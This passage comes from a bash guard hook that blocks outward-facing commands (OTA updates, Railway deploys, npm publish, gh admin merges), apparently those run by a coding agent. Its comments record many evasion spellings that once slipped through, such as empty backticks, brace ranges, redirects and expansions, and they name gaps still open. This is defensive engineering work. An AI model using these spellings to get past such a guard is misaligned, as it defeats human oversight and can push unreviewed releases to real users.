# because each hides a spelling the others show: a quoted VALUE (`--auto
# "--admin"`) survives only in raw $CMD, a quoted-split NAME (`--ad"min"`) is
# reconstructed only in $WORDS, and a SPAN-split name (`--ad``min`,
# `--ad${UNSET}min`) only in $WORDS_VANISHED. Reading all of them is free HERE
# and only here — a deny-only check can ADD a deny but can never grant a
# carve-out, so its false positives fall on the safe side. Do NOT reuse this for
# a check that GRANTS a carve-out: there, reading more renderings widens what
# gets waved through.
#
# RENAMED from `scan_both` 2026-09-06 (security review of PR #926, finding C4).
# It reads EIGHT renderings now (a fourth joined 2026-09-07, the two comment-blind ones with rows CB, the two heredoc ones with rows HQ), and a name asserting a count while the body
# reads three is the kind of drift this file has been bitten by before.
#
# $WORDS_VANISHED ADDED in the same change, and this was an effective GRANT, not
# merely a missed deny: `gh pr merge 42 --auto --ad``min` was ALLOWED. Real argv
# is `--auto --admin`, an administrator merge that bypasses branch protection —
# so with no --admin deny, the --auto carve-out proceeded and waved through the
# exact thing the carve-out's own stated premise (that branch protection still
# gates the merge) depends on NOT happening. Neither $CMD nor $WORDS contains
# `--admin` for that spelling, and an empty backtick pair carries no `$`, so the
# CLAUSE `$`-mask that catches the `${UNSET}` spelling never fired either.
# `eas build --platform ios --auto-su``bmit` (a store submission) was the same
# gap at the sibling call site. UNION, not substitution: $WORDS_VANISHED is
# ADDED to the existing two, never swapped in — deletion disarms exactly the
# presence checks this helper performs, so it must never be the only rendering
# a flag name is looked for in.
#
# The renderings are joined by NEWLINES and MUST stay that way. Concatenated,
# a seam spells flags present in NO string — end-of-$CMD `--ad` plus
# start-of-$WORDS `min` reads as `--admin` — and grep being line-oriented is the
# only thing making a boundary-spanning match impossible. The two
# "the $CMD/$WORDS seam cannot forge ..." assertions in
# test-guard-outward-cli.sh go RED if this is ever "simplified" to "$CMD$WORDS";
# the third rendering adds a second seam with the identical hazard and its own
# assertion. A FOURTH rendering ($WORDS_VANISHED_BLIND) joined on 2026-09-06 and
# introduces a THIRD seam, which is NOT yet pinned — the sentence above claimed
# each new rendering brings its own assertion, and that stopped being true at the
# fourth. Not live (newline-joined, grep is line-oriented), so this is a
# mutation-detection gap rather than a bypass: "simplifying" the join would go
# undetected at that seam specifically.
#
# Case-SENSITIVE by design — no `-i`, unlike the invocation matchers below.
# These patterns match flag NAMES, which the target CLIs themselves treat
# case-sensitively: `--ADMIN` is not a real flag, and a case-insensitive `-R`
# would false-match ordinary text. See the header's FLAG-detection note.
#
# PRECONDITION: call only AFTER `$CMD` (from the jq extraction), `$WORDS`, `$WORDS_VANISHED`
# and `$WORDS_VANISHED_BLIND`
# are assigned, and only from a DENY-shaped check — never to GRANT a carve-out. Extracting this
# helper removed the last per-call-site reminder of both, so they are stated here, on the
# code that depends on them. An early call does NOT abort: `set -uo pipefail` has no `-e`, so
# the unbound-variable message goes to stderr and `grep`'s failure is swallowed by the `if`
# — the check silently reports "no match" and the guard FAILS OPEN. That is the shape the
# four degraded exit-early paths above (no-jq, jq-extraction failure, lib unsourceable,
# blank rendering) would create if one ever grew a flag scan.
scan_renderings() { grep -Eq "$1" <<< "$CMD
$WORDS
$WORDS_VANISHED
$WORDS_VANISHED_BLIND
$WORDS_UNCOMMENTED
$WORDS_UNCOMMENTED_VANISHED
$WORDS_HDC
$WORDS_HDC_VANISHED
$WORDS_UNESC"; }

# Necessary-substring fast path (project_per_bash_hook_overhead): a command
# without ANY of these literal substrings cannot match any predicate below.

# --- eas -------------------------------------------------------------------
# eas update/publish/submit (space-separated subcommand).
if grep -Eqi "${_OUT_POS_PREFIX_W}eas${_OUT_DD}${_OUT_SEP}(update|publish|submit)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: command-position 'eas update/publish/submit' publishes an OTA update or app-store submission — the exact class of the 2026-08-16 accidental-OTA incident. Read-only forms (eas update:list, eas update:view, eas whoami, ...) are unaffected. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
# eas update:* MUTATING colon subcommands — verified against `eas update
# --help` (eas-cli 20.1.0); see the header's DOCUMENTED RESIDUALS entry for
# the verified-read-only counterpart (update:list/view/insights, unaffected
# by this pattern since the colon puts them outside this alternation).
if grep -Eqi "${_OUT_POS_PREFIX_W}eas${_OUT_DD}${_OUT_SEP}update:(delete|edit|republish|revert-update-rollout|roll-back-to-embedded|rollback)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: command-position 'eas update:delete/edit/republish/revert-update-rollout/roll-back-to-embedded/rollback' mutates what OTA update end users receive — the same incident class as bare 'eas update'. Read-only colon forms (eas update:list, eas update:view, eas update:insights) are unaffected. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
# eas channel:*/branch:* MUTATING colon subcommands — a channel repoint or a
# branch delete changes which update end users receive, an effect identical to
# the already-denied `eas update:*` forms (review round 3 found all of these
# ALLOWED). Read-only `:list`/`:view` forms stay allowed.
if grep -Eqi "${_OUT_POS_PREFIX_W}eas${_OUT_DD}${_OUT_SEP}(channel|branch):(create|edit|delete|rename)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: command-position 'eas channel:/branch: create/edit/delete/rename' repoints or deletes the channel/branch that decides which OTA update end users receive — the same effect class as 'eas update'. Read-only forms (eas channel:list, eas branch:view, ...) are unaffected. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
# `eas build --auto-submit` (and --auto-submit-with-profile) submits the
# resulting binary to the store as soon as the build finishes — a store
# mutation wearing a build command's name. Plain `eas build` stays allowed.
# Flag scan via scan_renderings (see its definition for why every rendering is read
# and why they must stay newline-joined). No trailing boundary, so
# `--auto-submit-with-profile` is caught by the same pattern. Leading boundary
# is `_OUT_FLAG_LEAD` (see its own definition) so a default-value expansion
# (`${x:---auto-submit}`) cannot donate the flag's boundary.
if grep -Eqi "${_OUT_POS_PREFIX_W}eas${_OUT_DD}${_OUT_SEP}build${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   && scan_renderings "${_OUT_FLAG_LEAD}"'--auto-submit'; then
  deny "guard-outward-cli: command-position 'eas build --auto-submit' submits the finished binary to the app store — an outward mutation, not just a build. Plain 'eas build' is unaffected. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- railway -----------------------------------------------------------------
# `run` is included: `railway run <cmd>` executes an ARBITRARY command with the
# live service's env injected — including the production DATABASE_URL (this
# repo's own prod backfill/seed docs use exactly that shape), so it is at least
# as outward as `railway up`.
if grep -Eqi "${_OUT_POS_PREFIX_W}railway${_OUT_DD}${_OUT_SEP}(up|deploy|redeploy|restart|down|delete|remove|rm|run)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: command-position 'railway up/deploy/redeploy/restart/down/delete/remove/rm/run' mutates a live Railway service ('railway run' executes an arbitrary command with the LIVE service env, incl. the production DATABASE_URL). Read-only forms (railway status, railway logs, railway whoami, ...) are unaffected. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
# railway variable set/delete (production secrets/env vars) and
# service/environment delete — a level deeper than the top-level verbs
# above, and at least as dangerous (an overwritten secret or a deleted
# service/environment is not recoverable by a redeploy the way up/down are).
if grep -Eqi "${_OUT_POS_PREFIX_W}railway${_OUT_DD}${_OUT_SEP}(variable|variables|vars|var)${_OUT_DD}${_OUT_SEP}(set|delete)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: command-position 'railway variable/vars/var set/delete' mutates a live service's environment variables (may include production secrets). Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
if grep -Eqi "${_OUT_POS_PREFIX_W}railway${_OUT_DD}${_OUT_SEP}(service|environment)${_OUT_DD}${_OUT_SEP}delete${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: command-position 'railway service/environment delete' deletes a live Railway service or environment. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- npm publish -------------------------------------------------------------
if grep -Eqi "${_OUT_POS_PREFIX_W}npm${_OUT_NPM_BARE_FLAGS}${_OUT_DD}${_OUT_SEP}${_OUT_NPM_PUBLISH}${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: command-position 'npm publish' pushes a package to the registry. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- this repo's OWN OTA publish scripts -------------------------------------
# `npm run update:preview` / `npm run update:production` exec
# `eas update --branch preview|production --platform all` against
# https://api.ocrecipes.com — a real OTA to real users, i.e. EXACTLY the
# incident class this hook exists for, reached through a command word the
# `npm publish` and `eas update` patterns above both miss. Review round 3
# found both ALLOWED, while this hook's own deny message and self-tests
# asserted they were safe. The sanctioned flow is now
# `ALLOW_OUTWARD_CLI=1 npm run update:preview -- --message "…"`.
# `run-script` is npm's alias for `run`; it is listed FIRST so leftmost-longest
# alternation cannot settle on the `run` prefix. `pnpm`/`yarn` are spelled out
# in the ANCHORED alternation — "pnpm contains npm" only helps the unanchored
# crude test; a command-position anchor sees the `p` before `npm` and misses it
# (caught by this file's own `pnpm run update:preview` case). The bare-script
# spelling that yarn/pnpm accept WITHOUT `run` gets its own pattern.
#
# FLAG RUNS: the first shape of this pattern required the script name to sit
# IMMEDIATELY after `run`, so any flag between them walked straight through —
# `npm run --silent update:preview`, `npm run -s update:preview`, and
# `npm --loglevel=error run update:preview` all ALLOWED, on the exact command
# class this block exists for. That is this repo's own
# `deny-gate-flag-presence-check-needs-raw-text-and-every-spelling` lesson
# recurring inside its own fix: matching the bare spelling of a command is not
# matching the command. `_OUT_FLAG_RUN` absorbs zero-or-more `-`/`--` flag words
# (with or without `=value`) in BOTH positions — before `run` (npm global flags)
# and after it (npm run flags). It deliberately does NOT absorb a non-flag word,
# so `npm run build update:preview` still does not match: only flags may
# intervene, never another script name.
# The optional trailing `([[:space:]]+[^-[:space:]][^[:space:]]*)?` absorbs a
# SPACE-SEPARATED flag value (`--loglevel error`, `-C /tmp`, `-w pkg`). Without
# it the run broke at the mandatory trailing space and `npm run --loglevel error
# update:preview`, `npm -C /tmp run update:preview` and `yarn --loglevel error
# update:preview` all ALLOWED — the first version of this fix closed only the
# single-token spellings (`-s`, `--silent`, `--flag=value`) while its own doc
# claimed "every spelling", which is the same overclaim one layer down.
# COST, accepted deliberately: the value-absorption is greedy-with-backtracking,
# so a command that runs a DIFFERENT script with a flag AND names update:preview
# as a later argument (`npm run --silent build update:preview`) now denies. That
# is fail-CLOSED on a command essentially nobody writes, and the plain
# no-flag form (`npm run build update:preview`) still ALLOWS — pinned both ways.
# INTERIOR REDIRECTS, 2026-09-07: both SEPARATOR slots here take `$_OUT_SEP` —
# the one before each flag word and the mandatory trailing one before the next
# real word. Two distinct bypasses, not one: the trailing slot covers
# `npm>/dev/null run update:preview` and `npm run 2>&1 update:preview`, and the
# flag-leading slot covers `npm >/dev/null --silent run update:preview`, which the
# trailing fix ALONE still allowed (the flag group demands `-` right after its
# whitespace, so a redirect before a FLAG kept the whole run from matching).
# Both build the real OTA-publish argv.
#
# THE FLAG-VALUE SUB-GROUP TAKES THE ABSORBER TOO (2026-09-07, security review).
# An earlier revision of this comment declined that slot: "it separates a flag
# from its VALUE, not two required-adjacent command words, so it is not this
# absorber's job." That reasoned about the slot's SEMANTICS and never measured
# its EFFECT, and the effect was a live bypass of exactly the incident class this
# check exists for:
#
#   npm --loglevel silent run update:preview        -> DENY
#   npm --loglevel 2>&1 silent run update:preview   -> ALLOWED
#
# Both build the identical real argv (`npm --loglevel silent run update:preview`,
# confirmed with a PATH-shadowed argv stub) -- an OTA publish to real users. The
# mechanism needs a VALUE-TAKING flag: `npm --silent 2>&1 run update:preview`
# correctly DENIES, because a boolean flag lets the value sub-group absorb the
# redirect as its optional value. That control is what makes this precise rather
# than a guess, and it is pinned below.
#
# Deny-shaped, so the widening is monotone: `$_OUT_SEP` at zero iterations is
# byte-identical to the `[[:space:]]+` it replaces, so only redirect-bearing
# commands can change decision, and this check's only outcome is `deny`.
#
# Single-quoted so that the LITERAL TEXT `$_OUT_SEP` never survives into the
# pattern: each occurrence is expanded at assignment time and spliced between the
# single-quoted fragments. It is defined above (below the lib source), which is
# what makes that legal here.
#
# MOVED to `_OUT_SEP`'s definition (2026-09-16, round-2 security review): the
# assignment itself now lives right after `_OUT_SEP`, so `_OUT_LAUNCHER` (also
# defined there) can reuse this exact absorber instead of a closed
# per-launcher flag enumeration — see that comment for why. This comment
# block, documenting every historical bypass this grammar closes, stays here
# at its original site, right above its primary use site.
if grep -Eqi "${_OUT_POS_PREFIX_W}(npm|pnpm|yarn)${_OUT_FLAG_RUN}(${_OUT_WS_SCOPE})*(run(-s?c?r?i?p?t?)?|rum|ur|urn)${_OUT_FLAG_RUN}update:(preview|production)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_POS_PREFIX_W}(yarn|pnpm)${_OUT_FLAG_RUN}(${_OUT_WS_SCOPE_NV})*update:(preview|production)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_POS_PREFIX_W}(node|bun|deno)${_OUT_FLAG_RUN}((run|task)${_OUT_FLAG_RUN}|--run=)?update:(preview|production)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: command-position 'npm run update:preview/update:production' (and the yarn/pnpm bare-script equivalents) execs 'eas update --branch preview|production --platform all' against the production domain — a real OTA to real users, the exact class of the 2026-08-16 incident. Every OTHER 'npm run <script>' is unaffected. Bypass: ALLOW_OUTWARD_CLI=1 npm run update:preview -- --message \"...\" (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- narrow deny: a gated binary whose VERB is not literal text --------------
# Ruled 2026-09-03, option (c). This guard is a static-text matcher, but the
# shell produces the real token at expansion time, so a synthesized verb is
# invisible to EVERY rendering above -- not hidden by a boundary (finding
# A/B/C1) and not split by a vanishing sigil (Task 7), simply ABSENT until the
# shell builds it. Two shapes, both requiring the outward-facing smell to be
# present ALREADY:
#   (a) a gated BINARY in command position immediately followed by an
#       expansion where the verb belongs (`eas ${v:-update}`);
#   (b) an expansion in command position immediately followed by a gated VERB
#       (`${e:-eas} update`).
# A bare expansion in command position is NOT denied (`${EDITOR:-vim} notes`),
# and neither is an expansion in ARGUMENT position (`gh pr view ${NUM:-42}`).
# That narrowing is the deliverable -- the ruling is explicit that where the
# line falls was left to this implementation, not settled by the ruling.
#
# NEVER EVALUATES THE EXPANSION. Both sibling todos rule that mechanism out;
# executing attacker-supplied text to decide whether to block it would itself
# be the vulnerability.
#
# PLACEMENT IS LOAD-BEARING, not cosmetic. This block sits AFTER every
# eas/railway/npm boolean matcher and BEFORE the gh pr merge block, because
# two Task 7 constructions (`npm ${FLAGS} publish`, `railway ${X} up`) match
# shape (a) as well as their own family's check. Placed any earlier it would
# fire first and STEAL their deny reason, turning the assertions that pin
# those families into decorations -- this repo's own
# docs/solutions/logic-errors/deny-reason-assertion-goes-stale-when-a-stricter-branch-fires-first-2026-09-03.md
# defect, which is why those two rows assert their family's reason string and
# would fail loudly if this block were moved up.
# THE THIRD ARM BELOW CLOSES ITS VERB WITH _OUT_POS_SUFFIX, not `([[:space:]]|$)`, and that one
# token was a live TWO-GUARD bypass until 2026-09-17. Taken one axis at a time the guard was
# fine: a substitution-rendered binary with a spaced verb was denied HERE, and a glued redirect
# in the namespace->verb slot was denied by the literal `gh pr merge` check. Their COMPOSITION
# escaped both -- the substitution defeats the literal check-s command-position anchor, and the
# glued `>` is neither `[[:space:]]` nor end-of-string, so this arm-s trailing boundary failed.
# Real argv measured with a shim first on PATH, so nothing reached a real gh; merge-review-guard
# missed the same string, so an unreviewed merge ran with BOTH guards satisfied.
# A CORPUS THAT VARIES ONE AXIS AT A TIME CANNOT CONTAIN THIS ROW. _OUT_POS_SUFFIX already
# spells the closer class every sibling arm uses; this arm had simply never adopted it.
_OUT_EXPANSION_TOKEN='(\$\{[^}]*\}|\$\([^)]*\)|`[^`]*`|\$[A-Za-z_][A-Za-z0-9_]*)'
_OUT_GATED_BIN='(eas|railway|npm|pnpm|yarn|gh)'
_OUT_GATED_VERB='(update|publish|submit|build|up|deploy|redeploy|restart|down|delete|remove|rm|run|pr|release|repo|api)'
if grep -Eq "${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL_CH}${_OUT_GATED_BIN}${_OUT_DD}${_OUT_SEP}${_OUT_EXPANSION_TOKEN}" <<< "$WORDS_SCAN" \
   || grep -Eq "${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL_CH}${_OUT_GATED_BIN}${_OUT_SEP}pr${_OUT_SEP}${_OUT_EXPANSION_TOKEN}" <<< "$WORDS_SCAN" \
   || grep -Eq "${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL_CH}${_OUT_EXPANSION_TOKEN}${_OUT_SEP}${_OUT_GATED_VERB}${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: an outward-facing CLI is named in command position but the verb is not literal text (an expansion or substitution supplies it), so this hook cannot tell a read-only call from a mutating one — denying, per the 2026-09-03 narrow-deny ruling. A literal verb is unaffected. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- narrow deny: an outward CLI given as a container's ENTRY POINT --------------------------
# `docker run --entrypoint eas IMAGE update` runs `eas update` inside the container: the entry
# point is the command and the words after the image are its arguments. The runner grammar in
# _OUT_PRIV_WORD cannot read it, because the binary comes BEFORE the image and the verb after
# it, so `docker run IMAGE eas update` denies while this spelling was ALLOWED on `main`
# (2026-11-27). This arm reads `(docker|podman) [container] run` and the compose `run` forms,
# any words up to `--entrypoint BIN` or `--entrypoint=BIN` (a path before BIN too), then any
# words of the same simple command up to a gated verb of that binary. The verb list is per
# binary and copies the literal checks (gh's from GH_MUTATING_RE; keep them in step), an
# expansion as the verb denies as it does bare, so `--entrypoint eas IMAGE whoami` and
# `--entrypoint npm IMAGE test` stay allowed. OVER-READS, accepted: the words between are not
# parsed, so a gated verb anywhere later in the same simple command denies (an image named
# `update`, a `gh api` GET, `--entrypoint npm IMAGE install $PKG`), and `docker create` is left out
# because it starts nothing (`docker start` then runs the stored command: documented, open). A shell
# as the entry point and compose's `--entrypoint 'CMD'` string are read by the string-wrapper reader.
_OUT_CE_BINVERB='(eas'"$_OUT_CE_WORDS"'(update|publish|submit|build'"$_OUT_CE_WORDS"'--auto-submit|update:(delete|edit|republish|revert-update-rollout|roll-back-to-embedded|rollback)|(channel|branch):(create|edit|delete|rename))|railway'"$_OUT_CE_WORDS"'(up|deploy|redeploy|restart|down|delete|remove|rm|run|service|environment|variables?|vars?)|(npm|pnpm|yarn)'"$_OUT_CE_WORDS"'(publish|update:(preview|production))|gh'"$_OUT_CE_WORDS"'(pr'"$_OUT_SEP"'(merge|create|comment|close|edit|ready|reopen|review|lock|unlock|update-branch|revert)|release'"$_OUT_SEP"'(create|delete|delete-asset|edit|upload)|repo'"$_OUT_SEP"'(create|delete|archive|unarchive|edit|rename|sync|fork)|api)|(eas|railway|npm|pnpm|yarn|gh)'"$_OUT_CE_WORDS$_OUT_EXPANSION_TOKEN"')'
if grep -Eqi "${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL_CH}${_OUT_CE_RUN}${_OUT_CE_WORDS}--entrypoint(=|${_OUT_SEP})(${_OUT_PATH_PREFIX})?${_OUT_CE_BINVERB}${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: a container run names an outward-facing CLI (eas/railway/npm/pnpm/yarn/gh) as its --entrypoint, and a gated verb of that CLI follows the image, so the container runs that command (for example 'docker run --entrypoint eas IMAGE update' runs 'eas update', the 2026-08-16 accidental-OTA class). Read-only verbs are unaffected. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- narrow deny: an INTERPRETER whose verb slot is an expansion, WITH the OTA script present -
# `_OUT_GATED_BIN` above deliberately does NOT list node/bun/deno, and must not: that arm denies
# a gated binary followed by ANY expansion, and `node $SCRIPT`, `node $(which tsx)` and
# `deno run ${MOD}` are ordinary and everywhere. But once round 7 made those three recognised
# runners of `update:(preview|production)`, their expansion slot became the one cell the
# widening did not carry. Measured on the pre-fix tree: `npm $(echo run update:production)`
# DENIED while `node $(echo --run update:production)`, `bun $(echo run update:production)` and
# `deno $(echo task update:production)` all ALLOWED -- and that script execs
# `eas update --branch production --platform all`, a real OTA to real users. A reviewer
# confirmed by decoy that `$( )` genuinely delivers the verb under BOTH bash and zsh.
# THE PREDICATE IS A CO-OCCURRENCE, the shape this file already uses for the unreadable-value
# `gh api` case: an interpreter in command position whose next token cannot be read, AND the OTA
# script name somewhere in the same rendering. BOTH halves are required, and that is precisely
# what keeps ordinary interpreter use allowed -- `node $SCRIPT` and `node $(echo --run build)`
# carry no script name and are pinned as controls. It keys on the same literal as the fastpath
# needles added in the same round, so it is reachable by construction rather than by luck.
# BOTH HALVES ARE `-Eqi`, AND THE FIRST ONE WAS NOT UNTIL ROUND 9 MEASURED IT. Spelled `-Eq`,
# this arm was the only member of its family that was case-SENSITIVE, and that is not a
# theoretical spelling on a case-insensitive filesystem: `/opt/homebrew/bin/NODE` resolves and
# `NODE --version` prints a real version here, so `NODE $(echo --run update:production)` ALLOWED
# while its lowercase twin and the literal `NODE --run update:production` both denied. The
# fastpath already pays for case-insensitivity at this point (it matches under `nocasematch`),
# so the insensitivity was being dropped at the arm alone. There is no new over-denial surface:
# the predicate still requires command-position node/bun/deno AND an expansion AND the
# co-occurring script name.
if grep -Eqi "${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL_CH}(node|bun|deno)${_OUT_SEP}${_OUT_EXPANSION_TOKEN}" <<< "$WORDS_SCAN" \
   && grep -Eqi 'update:(preview|production)' <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: an interpreter (node/bun/deno) sits in command position with an EXPANSION in its verb slot while 'update:preview/update:production' appears in the same command - that script execs 'eas update --branch production --platform all', a real OTA to real users. The expansion cannot be read, so the verb it supplies cannot be checked, and denying is the safe direction for the 2026-08-16 incident class. Ordinary interpreter use with an expansion is unaffected: this fires ONLY when the OTA script name co-occurs. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- narrow deny: a gated binary/verb glued to a brace RANGE ({X..Y}) --------
# todos/archive/P2-2026-09-06-outward-cli-guard-brace-range-splits-token-with-no-sigil.md
# (ruled 2026-09-07, model B -- requires deliberate construction, no accident
# produces it; a documented residual, not a critical). Bash brace RANGE
# expansion splits a token exactly the way the block above does, but carries
# NO `$` and NO backtick anywhere: `eas up{d..d}ate` (real argv: `eas
# update`) and `gh pr me{r..r}ge 42` (real argv: `gh pr merge 42`) are both
# ALLOWED by every rendering above, because `{d..d}`/`{r..r}` are a SECOND,
# unrelated bash expansion mechanism this file's sigil-keyed checks were never
# built to see. This block extends the SAME shape-only, never-evaluate
# reasoning as the block immediately above (same `_OUT_GATED_BIN`/`_OUT_SEP`
# glue requirement, same placement rationale) to a brace-range token class.
#
# NEVER EVALUATES THE RANGE. A single-value range (`{e..e}`, X==Y) and a
# multi-value range (`{a..z}`, X!=Y) are DENIED IDENTICALLY -- distinguishing
# them would mean computing what the range expands to, which this file
# already refuses to do for the `$`/backtick expansion-token siblings, and
# `_OUT_POS_SUFFIX` already shipped the identical "any literal `{`/`}` is an
# unconditional boundary, whether or not the specific span is provably inert"
# conservatism for the closer-only case (see
# docs/solutions/logic-errors/cmd-position-anchor-missed-brace-backtick-bang-boundaries-2026-08-28.md).
# Ruling stated once, not re-derived per construction.
#
# PLACEMENT is load-bearing for the same reason as the block above (shares
# its home so it inherits the same "runs after eas/railway/npm, before gh pr
# merge" ordering -- see that block's own placement comment; the two blocks
# are kept SEPARATE rather than merged into one token class so a brace-range
# deny and an expansion-token deny each keep their own attributable reason
# string).
#
# TOOL-position (the binary NAME itself split -- `{e..e}as update`, `{g..g}h
# api ...`) is a KNOWN, DOCUMENTED GAP this block does not close: reaching
# this line requires the fast-path prefilter (stage 1/2 substring match, or
# the stage-3 `${`/`$(`/backtick/special-param decline) to NOT have taken the
# cheap exit first, and a brace range glued to the BINARY's own first letters
# supplies neither an intact `eas`/`gh` substring (stage 1/2) nor any of
# stage 3's decline sigils -- so `{e..e}as update --branch preview` and
# `{g..g}h api repos/o/r -X POST` take the cheap exit before $WORDS_SCAN is
# ever computed, and this line never runs for them. This todo's Scope
# Contract explicitly forbids the fix that would reach them ("no widening of
# the fast path's sigil class"), so TOOL-position is left as a documented
# residual rather than silently narrowed — see DOCUMENTED RESIDUALS below and
# repro-outward-cli-corpus.sh's NOTE6. VERB-position (the range glued inside
# the verb word, or following a `pr`/tool-name namespace) IS closed by this
# block: the binary name stays intact in raw text, so stage 1/2 already finds
# the needle and skips stage 3 entirely, reaching this line same as any other
# already-handled command. The third arm just below (an opaque range token
# then a gated VERB) is kept for defense in depth on a command that reaches
# this point via some OTHER trigger (e.g. an unrelated `$(...)` elsewhere in
# the same command) even though it is TOOL-position-shaped — not a claim that
# the 7 `r4brange-tool-*` corpus rows are closed by this change.
_OUT_BR_RANGE_TOKEN='[^;&|)`{}[:space:]]*\{[A-Za-z0-9]+\.\.[A-Za-z0-9]+(\.\.[+-]?[A-Za-z0-9]+)?\}[^;&|)`{}[:space:]]*'
# EXCLUSION, found by construct-and-run before this shipped (2026-09-14): the
# claim in this block's own deny message below -- "a range glued only AFTER an
# intact literal verb is unaffected, that already denies via the existing
# boundary check" -- is true of the VERDICT but was false of the REASON.
# `_OUT_POS_SUFFIX` already treats `{` as a valid closer, so `gh pr
# merge{1..3} 42`, `gh pr create{1..3} ...`, `gh pr comment{1..3} ...` and
# `gh api{1..3} ...` ALL also satisfy the arms above (the token's prefix IS
# the complete verb; the range just happens to sit at its very end) -- and
# because this block runs BEFORE the gh pr merge / gh pr create-comment / gh
# api checks below, it fired FIRST and reported ITS reason instead of theirs,
# exactly the deny-reason-assertion-goes-stale defect this repo has a named
# solution for. Measured: all four flipped from "without a REAL --auto
# flag"/"--repo/-R writes to a DIFFERENT..."/"mutating HTTP method" to this
# block's own reason before this exclusion existed. EAS, NPM AND RAILWAY never
# reach this line for the equivalent shape (`eas update{1..3}`, `npm
# publish{1..3}`, `railway up{1..3}`) -- their own checks run BEFORE this block
# and exit first, verified the same way -- so the exclusion only needs to name
# the gh verbs actually reachable here.
#
# PNPM AND YARN DO REACH THIS LINE, and an earlier version of this sentence
# listed them with the other three. Measured: `pnpm publish{1..3}` and
# `yarn publish{1..3}` go ALLOW on main -> DENY WITH THIS BLOCK'S OWN REASON
# here, so they arrive with no prior check having fired. The reason is not that
# they are handled earlier -- it is that THERE IS NO pnpm/yarn PUBLISH CHECK
# ANYWHERE: bare `pnpm publish`, `yarn publish` and `pnpm publish --access
# public` all ALLOW on main AND here, while `npm publish` denies.
#
# DO NOT "FIX" THE ATTRIBUTION BY ADDING THEM TO THE EXCLUSION. The sentence
# above used to invite exactly that, and it is the one edit that turns a
# fail-closed deny into an ALLOW with nothing behind it. The brace-range deny is
# currently the ONLY thing standing between `pnpm publish{1..3}` and a registry
# push. The pre-existing pnpm/yarn gap is a separate matter and is surfaced as
# its own question, not papered over here.
#
# ANCHORED TO COMMAND POSITION (CRITICAL, found by code-reviewer construct-
# and-run during this fix's own review, fixed same round): the first shipped
# version of this exclusion was a bare, position-unanchored substring search
# over the WHOLE $WORDS_SCAN -- so a LITERAL DECOY occurrence of
# `merge{1..3}`/`create{1..3}`/`comment{1..3}`/`api{1..3}` ANYWHERE in the
# command, including inside an unrelated argument, cancelled the entire
# brace-range narrow-deny block for the WHOLE command. Confirmed live before
# this fix: `eas up{d..d}ate --branch preview && echo merge{1..3}` ALLOWED
# (real argv: an OTA publish), where the bare `eas up{d..d}ate --branch
# preview` alone correctly denied -- the trailing `echo merge{1..3}` (not
# even command-position gh text) silenced the check via the unanchored
# exclusion, handing the bypass string straight out of the deny message this
# block itself emits. The fix: require the excluded shape to be gh AT
# COMMAND POSITION (`_OUT_POS_PREFIX`), not merely present as text anywhere
# -- the exact same anchoring discipline every OTHER check in this file
# already uses, which this exclusion skipped when first written.
#
# ROUND 3 (CRITICAL, found by code-reviewer round-2 construct-and-run,
# dispatch item 2's own adversarial-shape instruction). Command-position
# anchoring closed the INERT-PROSE decoy above but not a GENUINE one: the
# trigger arms and the exclusion were still two INDEPENDENT whole-command
# existence checks over `$WORDS_SCAN`, with no link between WHICH matched
# occurrence tripped the trigger and WHICH matched occurrence satisfies the
# exclusion. So a real, independently-ALLOWED gh construction sharing the
# excluded shape (bare `gh api{1..3}` with no mutating flag; bare `gh pr
# create{1..3}`/`gh pr comment{1..3}` with no `--repo`) ANYWHERE in the same
# command -- not decoy prose, a genuinely benign co-occurring command --
# satisfied the exclusion and silenced an UNRELATED, dangerous glued
# construction elsewhere in the same command line, on both orders:
# `eas up{d..d}ate --branch preview && gh api{1..3}` and
# `gh api{1..3} && eas up{d..d}ate --branch preview` both ALLOWED (real argv:
# an OTA publish; the trailing/leading `gh api{1..3}` is a real, harmless GET
# whose own benign-ness is exactly what let it silence the unrelated deny).
#
